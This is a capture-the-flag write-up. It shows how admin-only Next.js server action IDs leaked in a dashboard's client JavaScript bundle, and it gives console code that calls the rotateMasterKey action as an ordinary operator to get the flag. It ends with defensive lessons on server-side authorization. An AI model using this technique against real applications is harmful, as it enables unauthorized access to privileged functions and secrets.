# Need To Know — BYPASS CTF Writeup

| | |
|---|---|
| **Category** | Web Exploitation |
| **Points** | 250 |
| **Author** | `devjr` |
| **Flag** | `bypass{f1c7d2bb1aa2a930fc7bf031}` |

> A regional ops dashboard that a few teams use to keep tabs on fleet status day to day. The page itself is tidy -- a couple of stat tiles, nothing more. But browsers these days are handed a lot more than what actually gets drawn on screen, and not everyone who built this remembered that. Somewhere in what your browser already downloaded is a function this dashboard would rather you not call yourself.

## TL;DR

A Next.js (App Router) dashboard. The "Admin Tools" UI is only *rendered* for admins, but the client component that defines it — including the **server action IDs** — is shipped to every user in the downloaded JS. One of those actions, `rotateMasterKey`, returns the master key and **does not re-check the user's role**. Calling it directly as an operator returns the flag.

## 1. Recon

`https://16.178.198.97:8445/` is a Next.js app (`/_next/static/chunks/...`). The landing page has a staff login form with demo operator creds pre-filled (`ops_demo`). Signing in lands on `/dashboard`, which draws only three stat tiles:

```
ACTIVE VEHICLES 214 · ON-TIME % 96.3% · OPEN INCIDENTS 2
```

The downloaded bundles show the app uses React Server Components and **server actions** (`callServer`, `createServerReference`). Server action IDs are 40-hex strings; the login HTML already exposed one (`$ACTION_ID_…`), confirming the pattern.

## 2. The dashboard's own chunk leaks everything

Loading `/dashboard` pulls a page-specific chunk:

```
/_next/static/chunks/app/dashboard/page-072a1462d7823250.js
```

Deobfuscated, it defines an **Admin Tools** component and binds several server actions by ID:

```js
var r = s(2119);                                   // r.$ = createServerReference
var l = (0,r.$)("607f7769e56d192f55e330682d03024a29b94c9d"); // rotateMasterKey
var i = (0,r.$)("7fb44debca576332c92361f2f1de62b7a91422f1"); // stats
var c = (0,r.$)("83b3e16a42b36bd72d5c05c2b29946080843c8f9"); // maintenanceQueue
    (0,r.$)("1a1447b3c9cb14ab92595ef4126da3cda3bcd839");      // whoami
    (0,r.$)("a5b8c1700254906b8b9f3e720dd2717f4fdb6f17");      // login
var o = (0,r.$)("0432e71d89b082111f62fdd3f6956abbadbbf9e3"); // logout

function d(){ // AdminTools — only RENDERED for admins
  async function s(){ let e = await l(); // rotateMasterKey()
    t(x => [...x, "rotateMasterKey -> " + e.status + ": " + e.masterKey]); }
  ...
  // buttons: "Rotate Telematics Master Key", "View Maintenance Queue"
}
```

The `AdminTools` component is gated client-side (operators never see the buttons), but the component code — and the action IDs — are downloaded by everyone. `rotateMasterKey` clearly returns `{ status, masterKey }`.

## 3. Call the function yourself

Next.js server actions are invoked by `POST`ing to the current route with a `Next-Action: <id>` header. The cleanest way is to reuse the page's own `createServerReference` wrapper (module `2119`) so the request is encoded correctly:

```js
let req;
self.webpackChunk_N_E.push([[999999],{},(r)=>{ req = r; }]);   // grab webpack require
const mod = req(2119);                                          // exports $
const rotate = mod.$("607f7769e56d192f55e330682d03024a29b94c9d");
await rotate();
```

As the plain `ops_demo` operator, the results:

```json
rotateMasterKey -> { "status":"rotated", "masterKey":"bypass{f1c7d2bb1aa2a930fc7bf031}" }
maintenanceQueue -> [ {vehicle:"MF-0231",dueIn:"2 days"}, ... ]
whoami -> { "username":"ops_demo", "role":"operator" }
```

The `rotateMasterKey` action ran for an operator — no server-side role check — and returned the master key.

## Flag

```
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Takeaways

- **Client-side authorization is not authorization.** Hiding the "Admin Tools" buttons for non-admins does nothing; the server action must verify the caller's role itself.
- **RSC/server-action IDs ship to the browser.** Any client component that references an action exposes its invocation ID, and any user can POST that `Next-Action`. Treat every server action as a public, unauthenticated endpoint unless it checks the session.
- "Handed more than what gets drawn on screen" = the dashboard page chunk contained the full Admin Tools component, including actions the UI never surfaces for you.
